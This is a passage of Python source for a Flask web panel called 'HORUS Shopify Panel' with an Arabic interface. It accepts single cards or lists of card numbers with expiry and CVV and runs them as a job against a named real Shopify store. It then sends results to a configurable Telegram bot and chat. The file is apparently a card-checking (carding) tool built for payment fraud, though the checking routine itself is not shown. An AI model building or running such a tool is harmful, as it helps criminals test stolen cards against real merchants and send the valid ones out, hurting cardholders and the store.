        JOB["current"] = ""
        log_push(f"DONE | {counts}")

# ─── Flask app ───
app = Flask(__name__)

HTML = """<!doctype html><html lang="ar" dir="rtl"><head><meta charset="utf-8">
<title>HORUS Panel</title>
<style>
body{background:#0b0f14;color:#c9d1d9;font-family:system-ui,sans-serif;margin:0;padding:20px}
.card{background:#111820;border:1px solid #1f2937;border-radius:10px;padding:16px;margin-bottom:14px;max-width:900px;margin-inline:auto}
h1{color:#58a6ff;margin:0 0 14px}
label{display:block;margin:8px 0 4px;color:#8b949e;font-size:13px}
input,textarea{width:100%;background:#0d1117;border:1px solid #30363d;color:#c9d1d9;border-radius:6px;padding:9px;font-family:monospace;font-size:13px}
button{background:#238636;border:0;color:#fff;border-radius:6px;padding:10px 18px;cursor:pointer;font-weight:600;margin-top:10px}
button.red{background:#da3633}
button.gray{background:#30363d}
pre{background:#0d1117;border:1px solid #30363d;border-radius:6px;padding:10px;max-height:400px;overflow:auto;font-size:12px;white-space:pre-wrap}
.stats{display:flex;gap:10px;margin-top:10px;flex-wrap:wrap}
.stat{background:#0d1117;border:1px solid #30363d;border-radius:6px;padding:8px 12px;font-size:13px}
</style></head><body>
<div class="card">
<h1>🛡️ HORUS Shopify Panel v4.0</h1>
<label>Telegram Bot Token</label>
<input id="tok" placeholder="123456:ABC-DEF..." value="{{tok}}">
<label>Telegram Chat ID (User/Group)</label>
<input id="cid" placeholder="123456789" value="{{cid}}">
<label>Target Shopify Store URL</label>
<input id="tgt" value="{{tgt}}">
<button onclick="saveCfg()">💾 حفظ الإعدادات</button>
<button class="gray" onclick="testTg()">📨 إرسال رسالة تجريبية</button>
<div id="cfgMsg" style="margin-top:8px;color:#58a6ff"></div>
</div>

<div class="card">
<label>بطاقة واحدة (number|month|year|cvv)</label>
<input id="card1" placeholder="4111111111111111|12|2029|123">
<button onclick="runOne()">🔍 فحص بطاقة واحدة</button>
</div>

<div class="card">
<label>ملف بطاقات (سطر لكل بطاقة number|month|year|cvv)</label>
<textarea id="cards" rows="6" placeholder="4111111111111111|12|2029|123&#10;5555555555554444|01|2030|456"></textarea>
<button onclick="runMany()">🚀 فحص القائمة</button>
<button class="gray" onclick="refreshJob()">🔄 تحديث الحالة</button>
</div>

<div class="card">
<h3 style="color:#58a6ff;margin:0 0 10px">حالة الفحص</h3>
<div class="stats">
<div class="stat">حالة: <b id="jstate">-</b></div>
<div class="stat">تم: <b id="jdone">0</b>/<b id="jtotal">0</b></div>
<div class="stat">الحالي: <b id="jcur">-</b></div>
</div>
<pre id="jlog"></pre>
</div>

<script>
async function post(url, body){const r=await fetch(url,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)});return r.json()}
async function saveCfg(){const d=await post('/api/config',{bot_token:tok.value,chat_id:cid.value,target:tgt.value});cfgMsg.textContent=d.ok?'✅ تم الحفظ':'❌ خطأ'}
async function testTg(){const d=await post('/api/test_tg',{bot_token:tok.value,chat_id:cid.value});cfgMsg.textContent=d.ok?'✅ وصلت الرسالة':'❌ '+d.error}
async function runOne(){const c=card1.value.trim();if(!c)return alert('أدخل البطاقة');const d=await post('/api/run',{cards:[c]});if(!d.ok)alert(d.error);refreshJob()}
async function runMany(){const arr=cards.value.split('\\n').map(x=>x.trim()).filter(Boolean);if(!arr.length)return alert('أدخل بطاقات');const d=await post('/api/run',{cards:arr});if(!d.ok)alert(d.error);refreshJob()}
async function refreshJob(){const r=await fetch('/api/job');const j=await r.json();jstate.textContent=j.running?'يعمل':'متوقف';jdone.textContent=j.done;jtotal.textContent=j.total;jcur.textContent=(j.current||'-').slice(0,30);jlog.textContent=(j.log||[]).join('\\n');jlog.scrollTop=jlog.scrollHeight}
setInterval(refreshJob,1500);refreshJob();
</script></body></html>"""

@app.route("/")
def home():
    cfg = load_config()
    return render_template_string(HTML, tok=cfg.get("bot_token",""), cid=cfg.get("chat_id",""), tgt=cfg.get("target","https://obliphica.com"))

@app.route("/api/config", methods=["POST"])
def api_config():
    d = request.get_json(force=True) or {}
    cfg = load_config()
    cfg.update({"bot_token": d.get("bot_token","").strip(),
                "chat_id": d.get("chat_id","").strip(),
                "target": (d.get("target") or "https://obliphica.com").strip()})
    save_config(cfg)
    return jsonify({"ok": True})

@app.route("/api/test_tg", methods=["POST"])
def api_test_tg():
    d = request.get_json(force=True) or {}
    ok_, err = tg_send(d.get("bot_token",""), d.get("chat_id",""), "✅ HORUS Panel test message")
    return jsonify({"ok": ok_, "error": err})

@app.route("/api/run", methods=["POST"])
def api_run():
    if JOB["running"]:
        return jsonify({"ok": False, "error": "فحص شغال حالياً — انتظر يخلص"})
    d = request.get_json(force=True) or {}
    cards = d.get("cards") or []
    if not cards: return jsonify({"ok": False, "error": "لا توجد بطاقات"})
    cfg = load_config()
    t = threading.Thread(target=run_job, args=(cards, cfg.get("target","https://obliphica.com"),
                                               cfg.get("bot_token",""), cfg.get("chat_id","")), daemon=True)
    t.start()
    return jsonify({"ok": True})

@app.route("/api/job")
def api_job():
    return jsonify({k: JOB[k] for k in ("running","total","done","current","started","log")})

if __name__ == "__main__":
    print("🛡️  HORUS Panel → http://0.0.0.0:8080")
    app.run(host="0.0.0.0", port=8080, debug=False, threaded=True)
PYEOF
